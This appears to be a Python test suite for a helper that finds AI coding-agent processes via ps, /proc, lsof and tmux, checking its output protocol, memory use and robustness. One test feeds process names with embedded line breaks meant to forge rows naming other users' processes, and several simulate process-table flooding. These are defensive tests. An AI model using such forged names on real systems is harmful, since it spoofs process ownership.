    def test_probe_output_never_emits_a_lone_surrogate(self):
        out = io.StringIO()
        with mock.patch.object(helper, "probe", return_value={"ok": True, "home": "/home/\udcff"}), \
                mock.patch.object(helper.sys, "stdout", out):
            helper.probe_main()
        self.assertEqual(self.assert_strict_unicode(out.getvalue())["home"], "/home/\ufffd")

    def test_a_snapshot_goes_on_from_what_was_left_out_only_where_asked_to(self):
        asked = []
        with mock.patch.object(helper, "snapshot", lambda since: asked.append(since) or {"ok": True, "warnings": []}):
            self.run_main(*[dict({"id": 1, "cmd": "snapshot"}, **more)
                            for more in ({"since": True}, {}, {"since": None}, {"since": "true"})])
        self.assertEqual(asked, [True, False, False, False])

    def test_serving_takes_short_turns_between_threads(self):
        # With python's own, a request that is decided on while another
        # home's lines are parsed is decided too late.
        with mock.patch.object(helper.sys, "setswitchinterval") as turns:
            self.run_main({"id": 1, "cmd": "ping"})
        turns.assert_called_once_with(helper.THREAD_TURN_SECONDS)
        self.assertLessEqual(helper.THREAD_TURN_SECONDS, 0.001)

    def test_ping_echoes_id(self):
        (reply,) = self.run_main({"id": 7, "cmd": "ping"})
        self.assertEqual(reply["id"], 7)
        self.assertTrue(reply["ok"])
        self.assertEqual(reply["protocol"], 3)
        self.assertRegex(reply["sha256"], r"^[0-9a-f]{64}$")
        self.assertEqual(reply["euid"], os.geteuid())
        self.assertEqual(reply["stream"], helper.STREAM_ID)

    def test_ping_sha256_is_the_hash_of_the_helper_file(self):
        path = os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        with open(path, "rb") as handle:
            expected = hashlib.sha256(handle.read()).hexdigest()
        (reply,) = self.run_main({"id": 1, "cmd": "ping"})
        self.assertEqual(reply["sha256"], expected)

    def test_echo_returns_its_value_under_its_id(self):
        replies = self.run_main(
            {"id": 3, "cmd": "echo", "value": "first"},
            {"id": 4, "cmd": "echo", "value": {"n": 2}},
            {"id": 5, "cmd": "echo"},
        )
        self.assertEqual([r["id"] for r in replies], [3, 4, 5])
        self.assertTrue(all(r["ok"] for r in replies))
        self.assertEqual(replies[0]["value"], "first")
        self.assertEqual(replies[1]["value"], {"n": 2})
        self.assertIsNone(replies[2]["value"])

    def test_unknown_command_keeps_id(self):
        (reply,) = self.run_main({"id": 12, "cmd": "nope"})
        self.assertEqual(reply["id"], 12)
        self.assertFalse(reply["ok"])

    def test_concurrent_writes_do_not_interleave(self):
        sink = io.StringIO()
        previous = helper._OUT
        helper._OUT = sink
        try:
            def work(n):
                for i in range(200):
                    helper.write_line({"event": "t", "n": n, "i": i, "pad": "x" * 500})
            threads = [threading.Thread(target=work, args=(n,)) for n in range(8)]
            for t in threads:
                t.start()
            for t in threads:
                t.join()
        finally:
            helper._OUT = previous
        lines = sink.getvalue().splitlines()
        self.assertEqual(len(lines), 1600)
        for line in lines:
            json.loads(line)

    def test_an_answer_goes_ahead_of_the_events_that_wait(self):
        # A home that floods always has its next line ready. Each time one
        # was written its thread took the output back before the answer
        # waiting for it had woken, and on a slow link lines of megabytes
        # went first until the Mac gave up on the helper.
        class SlowOut(object):
            """Every line but the first waits for the test to let it by."""

            def __init__(self):
                self.lines, self.started = [], threading.Semaphore(0)
                self.go = threading.Semaphore(0)

            def write(self, text):
                self.lines.append(json.loads(text))
                self.started.release()
                self.go.acquire(timeout=5)

            def flush(self):
                pass

        out = SlowOut()
        with mock.patch.object(helper, "_OUT", out):
            relay = helper.HookRelay()
            self.addCleanup(relay.close)
            for n in range(6):
                self.assertTrue(relay.emit({"event": "hook", "home": "/home/a", "n": n}))
            # The first is on its way, and nothing takes its place.
            self.assertTrue(out.started.acquire(timeout=5))
            answers = [threading.Thread(target=helper.write_line, args=({"id": n},)) for n in (1, 2)]
            for answer in answers:
                answer.start()
            self.assertTrue(wait_until(lambda: helper._TURN.answers == 2))
            for _ in range(8):
                out.go.release()
            for answer in answers:
                answer.join(5)
            self.assertTrue(wait_until(lambda: len(out.lines) == 8))
        self.assertEqual([line.get("n", "answer") for line in out.lines],
                         [0, "answer", "answer", 1, 2, 3, 4, 5])
        self.assertEqual(sorted(line["id"] for line in out.lines[1:3]), [1, 2])

    def test_an_output_that_is_gone_keeps_nobody_waiting(self):
        # The writer goes on to its next event, and the next answer fails
        # as the last did rather than wait for a turn that never comes.
        gone = mock.Mock()
        gone.write.side_effect = BrokenPipeError
        with mock.patch.object(helper, "_OUT", gone):
            for _ in range(2):
                with self.assertRaises(BrokenPipeError):
                    helper.write_line({"id": 1})
                with self.assertRaises(BrokenPipeError):
                    helper.write_text("{}\n")
        self.assertFalse(helper._TURN.writing)
        self.assertEqual(helper._TURN.answers, 0)

    def test_homes_override(self):
        a = tempfile.mkdtemp(prefix="swarmbar-home-a-")
        b = tempfile.mkdtemp(prefix="swarmbar-home-b-")
        try:
            with mock.patch.dict(os.environ, {
                    "SWARMBAR_HELPER_HOMES": a + ":" + b + ":/nonexistent-home"}):
                self.assertEqual(helper.home_dirs(), [a, b])
        finally:
            shutil.rmtree(a, ignore_errors=True)
            shutil.rmtree(b, ignore_errors=True)

    def test_non_root_sees_only_own_home(self):
        env = dict(os.environ)
        env.pop("SWARMBAR_HELPER_HOMES", None)
        with mock.patch.dict(os.environ, env, clear=True), \
                mock.patch.object(os, "geteuid", return_value=1000):
            self.assertEqual(helper.home_dirs(), [os.path.expanduser("~")])

    def test_a_home_with_several_names_is_listed_by_one(self):
        root = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-names-"))
        self.addCleanup(shutil.rmtree, root, True)
        links = [os.path.join(root, name) for name in ("a", "b")]
        real, other = os.path.join(root, "m"), os.path.join(root, "z")
        for home in (real, other):
            os.mkdir(home)
        for link in links:
            os.symlink(real, link)
        env = dict(os.environ)
        env.pop("SWARMBAR_HELPER_HOMES", None)

        def homes(candidates, entry):
            with mock.patch.dict(os.environ, env, clear=True), \
                    mock.patch.object(helper, "owned_home", return_value=True), \
                    mock.patch.object(helper, "home_candidates", return_value=candidates), \
                    mock.patch("pwd.getpwuid", side_effect=entry):
                return helper.home_dirs()

        def named(directory):
            return lambda uid: mock.Mock(pw_dir=directory)
        every = links + [real, other]
        # By what its owner's own entry calls it, wherever that sorts and
        # whether or not that is a link: it is how their agents spell it.
        self.assertEqual(homes(every, named(real)), [real, other])
        self.assertEqual(homes(every, named(links[1])), [links[1], other])
        self.assertEqual(homes(every, named(links[1] + "/")), [links[1], other])
        # An entry spelled some other way, or gone since: the directory's
        # own name, else the first of the links.
        for entry in (named("/elsewhere/m"), KeyError("no such uid")):
            self.assertEqual(homes(every, entry), [real, other])
            self.assertEqual(homes(links + [other], entry), [links[0], other])


PS_SAMPLE = (
    "    1     0 0 root     ?        systemd         /sbin/init splash\n"
    "  500     1 1000 u        pts/1    tmux: server    tmux new -s work\n"
    "  610   500 1000 u        pts/2    bash            -bash\n"
    "  700   610 1000 u        pts/2    claude          claude --resume abc --model x\n"
    "  800     1 1000 u        ?        node            node /home/z/bearcode-cli/apps/kimi-code/dist/main.mjs --yolo\n"
)


def completed(argv, code, out):
    import subprocess
    return subprocess.CompletedProcess(argv, code, out.encode("utf-8"), b"")


# The columns procps 4 reads the arguments and the environment of every process
# on the host for, whichever of them it was asked about, and holds them all
# before it prints a line (pr_comm and pr_args of its src/ps/output.c).
DEAR_COLUMNS = {"comm", "ucomm", "ucmd", "args", "cmd", "command", "environ"}


class FakeTable(object):
    """A process table, written as `ps -o pid=,ppid=,uid=,user=,tty=,comm=,args=`
    prints one, that answers a `ps` command line, or a read of /proc, with
    just what it asked for. On Linux it answers no command line that asks for
    one of DEAR_COLUMNS. `facts` adds to a pid's row, or replaces, what
    those columns do not hold: ruid, pgid, tpgid, sess, stat, lstart, ucomm,
    stdin, and in fds the descriptors past that, {number: (path, "r", "w" or
    "u" for both), or None for closed}. Left out, every process leads its
    own group, the newest one on a terminal is in front, and all of them
    read their terminal and print to it. One whose stat is Z or X has ended,
    and a name is all that is left of it."""

    def __init__(self, text, facts=None):
        self.text = text
        self.rows = []
        for line in text.split("\n"):
            parts = line.split(None, 6)
            if len(parts) < 6 or not all(part.isdigit() for part in parts[:3]):
                continue
            pid, ppid, uid = parts[:3]
            self.rows.append({"pid": pid, "ppid": ppid, "uid": uid, "ruid": uid, "user": parts[3],
                              "tty": parts[4], "comm": parts[5], "pgid": pid, "sess": "0",
                              "args": parts[6].strip() if len(parts) > 6 else "",
                              "lstart": "Tue Dec 8 10:00:00 2026"})
        for row in self.rows:
            row.update((facts or {}).get(int(row["pid"]), {}))
        front = {}
        for row in sorted(self.rows, key=lambda each: int(each["pid"])):
            front[row["tty"]] = row["pgid"]
        for row in self.rows:
            row.setdefault("tpgid", "-1" if row["tty"].startswith("?") else front[row["tty"]])
            row.setdefault("stat", "S+" if row["pgid"] == row["tpgid"] else "S")
            row.setdefault("stdin", "/dev/" + row["tty"])

    def find(self, pid):
        return next((row for row in self.rows if row["pid"] == str(pid)), None)

    def ps(self, argv):
        """(output, exit status) of this ps command line."""
        if not self.rows:
            return self.text, 0
        columns = next(arg for arg in argv if arg.endswith("=")).split(",")
        if helper.platform.system() != "Darwin":
            dear = DEAR_COLUMNS & set(column[:-1] for column in columns)
            assert not dear, "%s asks for %s" % (argv, sorted(dear))
        rows = self.rows
        if "-p" in argv:
            wanted = argv[argv.index("-p") + 1].split(",")
            rows = [row for row in rows if row["pid"] in wanted]
        elif "-t" in argv:
            terminal = argv[argv.index("-t") + 1]
            rows = [row for row in rows if terminal in (row["tty"], "/dev/" + row["tty"])]
        lines = []
        for row in rows:
            name = row["comm"].split("/")[-1]
            row = dict({"ucomm": name[:16], "fname": name[:8], "command": row["args"]}, **row)
            if ended(row):
                # Beside the name for comm on Linux, in most versions, and in
                # its place on Darwin. Never for fname or ucomm.
                word = "<defunct>" if helper.platform.system() == "Darwin" else name + " <defunct>"
                row.update(comm=word, args=word, command=word)
            if columns[-1] != "comm=":
                row["comm"] = row["comm"][:16]
            lines.append(" ".join("%6s" % row[column[:-1]] for column in columns) + "\n")
        return "".join(lines), 0 if rows else 1

    def proc_bytes(self, pid, name, limit):
        """What /proc/<pid>/<name> holds, for Linux."""
        row = self.find(pid)
        if row is None:
            raise FileNotFoundError(2, "No such file or directory")
        if name.startswith("fdinfo/"):
            how = self.held(pid)[int(name[len("fdinfo/"):])][1]
            return ("pos:\t0\nflags:\t010%d00%d\nmnt_id:\t25\n" % (4, "rwu".index(how))).encode()[:limit]
        data = {
            "cmdline": lambda: "" if ended(row) else row["args"].replace(" ", "\0") + "\0",
            "comm": lambda: row["comm"] + "\n",
            "stat": lambda: "%s (%s) %s %s %s %s 34818 %s 0 %s" % (
                pid, row["comm"], row["stat"][0], row["ppid"], row["pgid"], row["sess"], row["tpgid"],
                " ".join(["0"] * 12 + ["12345"])),
            "status": lambda: "Name:\t%s\nUid:\t%s\t%s\t%s\t%s\n" % (
                row["comm"], row["ruid"], row["uid"], row["uid"], row["uid"]),
        }[name]()
        return data.encode("utf-8")[:limit]

    def held(self, pid):
        """{number: (path, how)} of what a process holds open. No standard
        input stands for one that cannot be read."""
        row = self.find(pid)
        if row is None:
            raise FileNotFoundError(2, "No such file or directory")
        if ended(row):
            # Linux gives what is left of it to root.
            raise PermissionError(13, "Permission denied")
        terminal = "/dev/null" if row["tty"].startswith("?") else "/dev/" + row["tty"]
        held = {0: (row["stdin"], "u") if row["stdin"] else None, 1: (terminal, "u"), 2: (terminal, "u")}
        held.update(row.get("fds", {}))
        return dict((number, each) for number, each in held.items() if each)

    def lsof(self, argv):
        """(output, exit status) of `lsof -p <pids> -d <first>-<last> -Fpfatdn`."""
        first, _, last = argv[argv.index("-d") + 1].partition("-")
        lines, code = [], 0
        for pid in argv[argv.index("-p") + 1].split(","):
            if self.find(pid) is None:
                code = 1
                continue
            lines.append("p" + pid)
            for number, (path, how) in sorted(self.held(pid).items()):
                if not int(first) <= number <= int(last or first):
                    continue
                kind = "PIPE" if path.startswith("pipe:") else "unix" if path.startswith("socket:") \
                    else "CHR" if path.startswith("/dev/") else "REG"
                named = kind in ("CHR", "REG")
                # A pipe has a handle of its own, and no name once the other
                # end is gone.
                lines += ["f%d" % number, "a" + (how if named else " "), "t" + kind]
                lines += ["n" + path] if named else ["d0x" + path.partition("[")[2].rstrip("]"), "n"]
        return "".join(line + "\n" for line in lines), code

    def proc_names(self, pid, name, limit):
        assert name == "fd", name
        names = sorted(str(number) for number in self.held(pid))
        return names[:limit], len(names) <= limit

    def proc_link(self, pid, name):
        held = self.held(pid)
        number = int(name[len("fd/"):])
        if number not in held:
            raise FileNotFoundError(2, "No such file or directory")
        return held[number][0]


def ended(row):
    """Whether this process of a FakeTable has ended."""
    return row["stat"][:1] in ("Z", "X")


def on_linux(table):
    """Patches the helper to run as on Linux, /proc being `table`'s."""
    return Together(mock.patch.object(helper.platform, "system", return_value="Linux"),
                    mock.patch.object(helper, "proc_bytes", table.proc_bytes),
                    mock.patch.object(helper, "proc_names", table.proc_names),
                    mock.patch.object(helper, "proc_link", table.proc_link))


def no_proc(*_):
    raise FileNotFoundError(2, "No such file or directory")


def on_darwin():
    """Patches the helper to run as on Darwin, which has no /proc. The
    machine that runs these tests may have one, and in it processes of its
    own by the numbers made up here."""
    return Together(mock.patch.object(helper.platform, "system", return_value="Darwin"),
                    mock.patch.object(helper, "proc_bytes", no_proc),
                    mock.patch.object(helper, "proc_names", no_proc),
                    mock.patch.object(helper, "proc_link", no_proc))


def on_each_system(table):
    """(name, context manager) for each system the helper reads processes
    on, whichever this is."""
    return (("Darwin", on_darwin()), ("Linux", on_linux(table)))


class Together(object):
    """Several patches as one context manager."""

    def __init__(self, *patches):
        self.patches = patches

    def __enter__(self):
        for patch in self.patches:
            patch.start()

    def __exit__(self, *_):
        for patch in reversed(self.patches):
            patch.stop()


class FakeRunner(object):
    """Stands in for helper.run_command so no test touches a real process."""

    def __init__(self, ps=None, panes=None, capture="", lsof="", ps_code=0, facts=None):
        self.table = FakeTable(ps if ps is not None else PS_SAMPLE, facts)
        self.panes, self.capture = panes or {}, capture
        self.lsof, self.ps_code = lsof, ps_code
        self.calls = []

    def __call__(self, argv, timeout=5, **options):
        self.calls.append(list(argv))
        if argv[0] == "ps":
            out, code = self.table.ps(argv)
            return completed(argv, self.ps_code or code, out)
        if argv[0] == "tmux":
            socket = argv[2]
            if "list-panes" in argv:
                if socket not in self.panes:
                    return completed(argv, 1, "")
                return completed(argv, 0, self.panes[socket])
            if "capture-pane" in argv:
                return completed(argv, 0, self.capture)
        if argv[0] == "lsof":
            return completed(argv, 0, self.lsof)
        return completed(argv, 1, "")


# A `ps` for a Mac on which one user runs `crowd` processes, each started
# with as long a list of arguments as the system allows. Prints the columns
# it is asked for, as fast as a real one, whoever else is there.
CROWDED_PS = """#!%s -I
import sys
crowd, width, others = %d, %d, %r
arguments = sys.argv[1:]
columns = next(a for a in arguments if a.endswith("=")).split(",")
wanted = arguments[arguments.index("-p") + 1].split(",") if "-p" in arguments else None
out = sys.stdout.buffer
def show(row):
    if wanted is None or row["pid"] in wanted:
        out.write((" ".join(row.get(c[:-1], "0") for c in columns)).encode() + b"\\n")
for row in others:
    show(row)
long = "/x/" + "y" * width
for pid in range(10000, 10000 + crowd):
    show({"pid": str(pid), "ppid": "1", "uid": "1000", "ruid": "1000", "user": "crowd", "tty": "??",
          "ucomm": "sleep", "comm": long, "args": long})
"""


class ProcessCostTests(unittest.TestCase):
    """What other users run costs the process table neither memory nor
    anybody else's place in it. Any local account can start thousands of
    processes that share one very long list of arguments, and ps prints
    each one's in full."""

    MINE = "  700   610 1001 a pts/2 claude claude --resume s1\n"

    def setUp(self):
        for patch in (mock.patch.object(helper, "tmux_sockets", return_value=[]),
                      mock.patch.object(helper, "process_cwd", return_value="/work"),
                      mock.patch.object(helper, "process_started_at", return_value=1.0),
                      mock.patch.object(helper, "real_uids", return_value={}),
                      mock.patch.dict(helper._LATE, clear=True),
                      mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid"))):
            patch.start()
            self.addCleanup(patch.stop)

    def crowd(self, count, uid=1000, comm="sleep", args="sleep 99", first=10000):
        return "".join("%d 1 %d crowd ? %s %s\n" % (pid, uid, comm, args)
                       for pid in range(first, first + count))

    def looked(self, work):
        """(work()'s result, the most python held while it ran, in bytes)."""
        import tracemalloc
        tracemalloc.start()
        try:
            result = work()
            return result, tracemalloc.get_traced_memory()[1]
        finally:
            tracemalloc.stop()

    def test_the_longest_arguments_of_thousands_cost_a_few_megabytes(self):
        # Asked of a real child, on a table no test could hold: 3000 lists
        # of 128 KB are 375 MB, and would be kept several times over.
        directory = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, directory, True)
        mine = {"pid": "700", "ppid": "610", "uid": "1001", "ruid": "1001", "user": "a", "tty": "ttys002",
                "ucomm": "2.1.0", "args": "/Users/a/.local/bin/claude --resume s1"}
        path = os.path.join(directory, "ps")
        with open(path, "w") as handle:
            handle.write(CROWDED_PS % (sys.executable, 3000, 128 * 1024, [mine]))
        os.chmod(path, 0o755)
        over, warnings = [], []
        with mock.patch.dict(os.environ, {"PATH": directory + ":/usr/bin:/bin"}), on_darwin(), \
                mock.patch.object(helper, "ARGS_SECONDS_PER_USER", 60), \
                mock.patch.object(helper, "ARGS_BUDGET_SECONDS", 60):
            table, peak = self.looked(lambda: helper.agent_processes(
                warnings, over=over, owners={1000, 1001}))
        self.assertEqual([(p["pid"], p["comm"]) for p in table], [(700, "claude")])
        self.assertEqual(table[0]["args"], "/Users/a/.local/bin/claude --resume s1")
        self.assertEqual((over, warnings), ([], []))
        self.assertLess(peak, 8 * 1024 * 1024)

    def test_linux_reads_only_the_start_of_each_processs_arguments(self):
        runner = FakeRunner(ps=self.crowd(4000) + self.MINE)
        asked = set()

        def proc_bytes(pid, name, limit):
            if name != "cmdline" or pid == 700:
                return runner.table.proc_bytes(pid, name, limit)
            asked.add(limit)
            # As long as asked for, however long that is.
            return b"/x/" + b"y" * (limit - 3)
        with mock.patch.object(helper, "run_command", runner), on_linux(runner.table), \
                mock.patch.object(helper, "proc_bytes", proc_bytes):
            table, peak = self.looked(lambda: helper.agent_processes([], owners={1000, 1001}))
        self.assertEqual([p["pid"] for p in table], [700])
        self.assertEqual(table[0]["args"], "claude --resume s1")
        self.assertLessEqual(max(asked), 8192)
        self.assertLess(peak, 8 * 1024 * 1024)
        # And ps itself is never asked for anybody's.
        self.assertFalse([call for call in runner.calls if "args=" in " ".join(call)])

    def test_the_whole_table_is_asked_for_without_arguments(self):
        # Nor for Darwin's comm, which is argv[0], as long as its user likes,
        # nor, with whose a process is and where it runs, for its ucomm.
        for system, patched in on_each_system(FakeTable(self.MINE)):
            runner = FakeRunner(ps=self.MINE)
            with self.subTest(system=system), patched, mock.patch.object(helper, "run_command", runner):
                self.assertEqual(len(helper.agent_processes([])), 1)
            listings = [call[-1].split(",") for call in runner.calls if "-axo" in call]
            self.assertFalse([columns for columns in listings if "args=" in columns], listings)
            (table,) = [columns for columns in listings if "ppid=" in columns]
            self.assertEqual([column for column in table if column in ("comm=", "ucomm=", "fname=")],
                             [] if system == "Darwin" else ["fname="])

    def test_no_ps_on_linux_reads_everybodys_arguments(self):
        # Every function here that starts ps, on each system. procps 4 read
        # up to 256 KB of each process on the host for a name, and kept it
        # until it had them all: a few thousand idle processes of any account
        # made that gigabytes, for every snapshot and every key press.
        with open(helper.__file__, encoding="utf-8") as handle:
            source = ast.parse(handle.read())
        starts_ps = set(
            function.name for function in ast.walk(source) if isinstance(function, ast.FunctionDef)
            for node in ast.walk(function) if isinstance(node, ast.List) and node.elts
            and getattr(node.elts[0], "value", None) == "ps")
        self.assertIn("process_table", starts_ps)
        me = os.geteuid()
        ps = PS_SAMPLE.replace(" 1000 ", " %d " % me)
        pane = {"socket": "/tmp/tmux-x/default", "id": "%3", "uid": me}
        table = FakeTable(ps)
        for system, patched in on_each_system(table):
            runner, asked = TmuxRecorder(ps=ps, panes={"/tmp/tmux-x/default": "%3 610\n"}), {}

            def run(argv, timeout=5, **options):
                if argv[0] == "ps":
                    columns = next(arg for arg in argv if arg.endswith("=")).split(",")
                    asked.setdefault(sys._getframe(1).f_code.co_name, set()).update(columns)
                return runner(argv, timeout, **options)
            # Under it a /proc with such processes, as the machine that runs
            # this may have.
            with self.subTest(system=system), mock.patch.object(helper, "proc_bytes", table.proc_bytes), \
                    patched, mock.patch.object(helper, "run_command", run), \
                    mock.patch.object(helper, "tmux_socket", return_value=[(pane["socket"], me)]), \
                    mock.patch.object(helper, "peer_pid", return_value=700), \
                    mock.patch.object(helper, "peer_uid", return_value=me):
                self.assertEqual(len(helper.agent_processes([])), 2)
                self.assertTrue(helper.target_still_there(700, "claude", pane))
                self.assertEqual(helper.peer_chain(None)[0], "claude")
                self.assertEqual(helper.processes_running_a_helper(), 0)
                helper.process_start(700)
                REAL_UIDS([700])
                # Text no process carries, so nothing is found to stop.
                helper.kill_marked("0" * 16, me)
            if system == "Darwin":
                # Whichever is not among them is one this test has to call.
                self.assertEqual(set(asked), starts_ps)
            else:
                self.assertEqual(set(asked), {"process_table", "on_terminal"})
                self.assertFalse(DEAR_COLUMNS & set(each[:-1] for columns in asked.values() for each in columns))
                # The name asked for instead does not say that one has ended.
                self.assertTrue(all({"fname=", "stat="} <= columns for columns in asked.values()), asked)

    def test_a_name_ps_cut_short_is_read_whole_only_where_it_matters(self):
        # fname shows 8 characters. Three agents' names are as long or
        # longer, and what else begins like them is no agent.
        names = {30: ("kimi-code", "node /x/run.js"), 31: ("opencode", "/usr/bin/x serve"),
                 32: ("opencode-lsp", "/usr/bin/x"), 33: ("kimi-codec", "/usr/bin/x"),
                 34: ("bearcode", "node /x/y.js"), 35: ("claudette", "/usr/bin/x")}
        ps = "".join("%d 1 1001 a pts/%d %s %s\n" % ((pid, pid) + each) for pid, each in names.items())
        ps += self.crowd(2000, comm="postgres-writer")
        table, read = FakeTable(ps), []

        def proc_bytes(pid, name, limit):
            if name == "comm":
                read.append(pid)
            if pid == 34 and name == "comm":
                # Ended meanwhile, so it is nobody's agent.
                raise ProcessLookupError(errno.ESRCH, "No such process")
            return table.proc_bytes(pid, name, limit)
        with on_linux(table), mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "proc_bytes", proc_bytes):
            found = dict((p["pid"], p["comm"]) for p in helper.agent_processes([], owners={1000, 1001}))
            self.assertEqual(found, {30: "kimi-code", 31: "opencode"})
            self.assertEqual(sorted(read), [30, 31, 32, 33, 34])
            rows = helper.on_terminal("/dev/pts/30", 1001, 5)
            self.assertEqual(rows[30]["comm"], "kimi-code")
            self.assertEqual(helper.on_terminal("/dev/pts/33", 1001, 5)[33]["comm"], "kimi-codec")

        # Not looked at is not the same as no agent.
        def out_of_descriptors(pid, name, limit):
            raise OSError(errno.EMFILE, "Too many open files")
        with on_linux(table), mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "proc_bytes", out_of_descriptors):
            self.assertIsNone(helper.agent_processes([], owners={1001}))
            self.assertIsNone(helper.on_terminal("/dev/pts/30", 1001, 5))

    def test_an_agent_that_has_ended_is_none(self):
        # It keeps its name until whoever started it takes note, which a
        # program that runs `codex exec` and forgets about it never does.
        # Read as live for as long, its open files were ones that could not
        # be read, by then only root's to look at, and every Codex row of
        # that home stood still.
        table = ("  500   1 1001 a ?     python3   python3 run.py\n"
                 "  700 500 1001 a pts/3 claude    claude --resume s1\n"
                 "  710 500 1001 a ?     codex     codex exec x\n"
                 "  720 500 1001 a ?     kimi-code /x/kimi-code\n"
                 "  730 500 1001 a ?     node      node /src/bearcode-cli/apps/kimi-code/dist/main.mjs\n"
                 "  800 500 1001 a pts/4 claude    claude --resume s2\n"
                 "  810 500 1001 a pts/5 codex     codex\n")
        facts = {700: {"stat": "Zs+"}, 710: {"stat": "Z"}, 720: {"stat": "X"}, 730: {"stat": "ZN"},
                 # Suspended is not ended.
                 800: {"stat": "T"}, 810: {"stat": "Sl+"}}
        for system, patched in on_each_system(FakeTable(table, facts)):
            runner, warnings, read = FakeRunner(ps=table, facts=facts), [], []

            def links(pid, limit=None):
                read.append(pid)
                return None if ended(runner.table.find(pid)) else []
            with self.subTest(system=system), patched, mock.patch.object(helper, "run_command", runner), \
                    mock.patch.object(helper, "proc_fd_links", links):
                found = helper.agent_processes(warnings, owners={1001})
                self.assertEqual([(p["pid"], p["comm"], "open_failed" in p) for p in found],
                                 [(800, "claude", False), (810, "codex", False)])
                self.assertEqual(warnings, [])
                self.assertEqual(read, [] if system == "Darwin" else [810])

    def test_what_nobody_reaped_crowds_nobody_out(self):
        # A container whose first process reaps nothing gathers thousands,
        # most of them root's, whose agents are looked for in the same rows.
        crowd = self.crowd(50, uid=1001, comm="curl")
        facts = dict((pid, {"stat": "Z"}) for pid in range(10000, 10050))
        runner, warnings = FakeRunner(ps=crowd + self.MINE, facts=facts), []
        with on_linux(runner.table), mock.patch.object(helper, "run_command", runner), \
                mock.patch.object(helper, "MAX_ROWS_PER_USER", 20):
            self.assertEqual([p["pid"] for p in helper.agent_processes(warnings, owners={1001})], [700])
        self.assertEqual(warnings, [])

    def test_a_programs_file_name_cannot_add_rows(self):
        # Darwin prints a line break in that name as it is, and the kernel
        # keeps 16 bytes of it: enough for a second row that names anybody's
        # process, with a parent and a user its writer chose.
        table = ("  610   1 1001 a ttys2 bash bash\n" + self.MINE.replace("pts/2", "ttys2")
                 + "  900   1 1000 b ? sleep /x/sleep 9\n")
        panes = {"/tmp/tmux-1001/default": "%3 610\n"}
        for name in ("\n700 1 0 9 r ?", "\n700 1 1001 1001", "x\n610 1 0 9 r ? q", "\n701 1 1001 1 a"):
            facts = {900: {"ucomm": name}}
            over, warnings, runner = [], [], FakeRunner(ps=table, panes=panes, facts=facts)
            with self.subTest(name=name), on_darwin(), mock.patch.object(helper, "run_command", runner), \
                    mock.patch.object(helper, "tmux_sockets",
                                      return_value=[("/tmp/tmux-1001/default", 1001)]), \
                    mock.patch.object(helper, "tmux_identity", return_value={}):
                self.assertEqual(sorted(helper.process_table().rows), [1000, 1001])
                (mine,) = helper.agent_processes(warnings, over=over, owners={1001})
                self.assertEqual((mine["pid"], mine["ppid"]), (700, 610))
                self.assertEqual(mine["pane"], {"socket": "/tmp/tmux-1001/default", "id": "%3"})
            self.assertEqual((over, warnings), ([], []))

    def test_an_agent_is_found_whatever_its_program_is_called(self):
        # Renamed by process.title; started by a path; BearCode as a bare
        # node; an npm shim's real program beside the shim; a file named
        # for its version, as Claude Code's and Grok's are.
        table = ("  10  1 1001 a pts/1 node    claude\n"
                 "  11  1 1001 a pts/2 2.1.0   /home/a/.local/bin/claude --resume\n"
                 "  12  1 1001 a pts/3 node    /usr/bin/node --flag /src/bearcode-cli/apps/kimi-code/dist/main.mjs --yolo\n"
                 "  13  1 1001 a pts/4 node    node /usr/local/bin/codex resume\n"
                 "  14 13 1001 a pts/4 codex   /usr/lib/node_modules/codex/vendor/codex resume\n"
                 "  15  1 1001 a pts/5 grok-1.0.0-lin /home/a/.grok/bin/grok\n"
                 "  16  1 1001 a pts/6 vim     vim claude\n")
        for system, patched in on_each_system(FakeTable(table)):
            with self.subTest(system=system), patched, \
                    mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
                found = dict((p["pid"], p["comm"]) for p in helper.agent_processes([]))
            self.assertEqual(found, {10: "claude", 11: "claude", 12: "bearcode", 14: "codex", 15: "grok"})

    def test_a_program_that_runs_as_something_else_is_no_agent(self):
        # Claude Code searches by running its own file as "rg".
        table = "  20  1 1001 a ttys1 claude rg --files\n"
        with on_darwin(), mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
            self.assertEqual(helper.agent_processes([]), [])

    def test_too_many_processes_leave_out_only_the_user_who_has_them(self):
        table = self.crowd(9, args="codex") + self.MINE
        for limits, named in (({"MAX_ROWS_PER_USER": 5}, ["crowd"]),
                              # Over in all, the one with the most goes.
                              ({"MAX_ROWS": 6}, ["crowd"])):
            for system, patched in on_each_system(FakeTable(table)):
                over, warnings = [], []
                with self.subTest(limits=limits, system=system), patched, \
                        mock.patch.multiple(helper, **limits), \
                        mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
                    found = helper.agent_processes(warnings, over=over, owners={1000, 1001})
                self.assertEqual([p["pid"] for p in found], [700])
                self.assertEqual(over, named)
                self.assertTrue([w for w in warnings if "crowd" in w], warnings)
        # A user who owns no home is nobody's `over`, which is about homes.
        over = []
        with on_darwin(), mock.patch.object(helper, "MAX_ROWS_PER_USER", 5), \
                mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
            self.assertEqual(len(helper.agent_processes([], over=over, owners={1001})), 1)
        self.assertEqual(over, [])

    def test_processes_started_as_another_user_count_against_who_started_them(self):
        # Set-uid programs print as root's. They must not fill root's share.
        facts = dict((pid, {"ruid": "1000"}) for pid in range(10000, 10009))
        table = self.crowd(9, uid=0, args="codex") + "  50  1 0 root pts/2 claude claude\n"
        for system, patched in on_each_system(FakeTable(table, facts)):
            over = []
            with self.subTest(system=system), patched, mock.patch.object(helper, "MAX_ROWS_PER_USER", 5), \
                    mock.patch.object(helper, "run_command", FakeRunner(ps=table, facts=facts)):
                found = helper.agent_processes([], over=over, owners={0, 1000})
            self.assertEqual([p["pid"] for p in found], [50])
            self.assertEqual(len(over), 1)

    def test_arguments_that_cannot_be_read_in_time_leave_out_only_their_user(self):
        table = self.crowd(3) + self.MINE

        class Slow(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if "pid=,args=" in argv and "10000" in argv[-1]:
                    # Charged to them too, should it never end.
                    self.charged = options.get("charge")
                    raise subprocess.TimeoutExpired(argv, timeout)
                return FakeRunner.__call__(self, argv, timeout, **options)
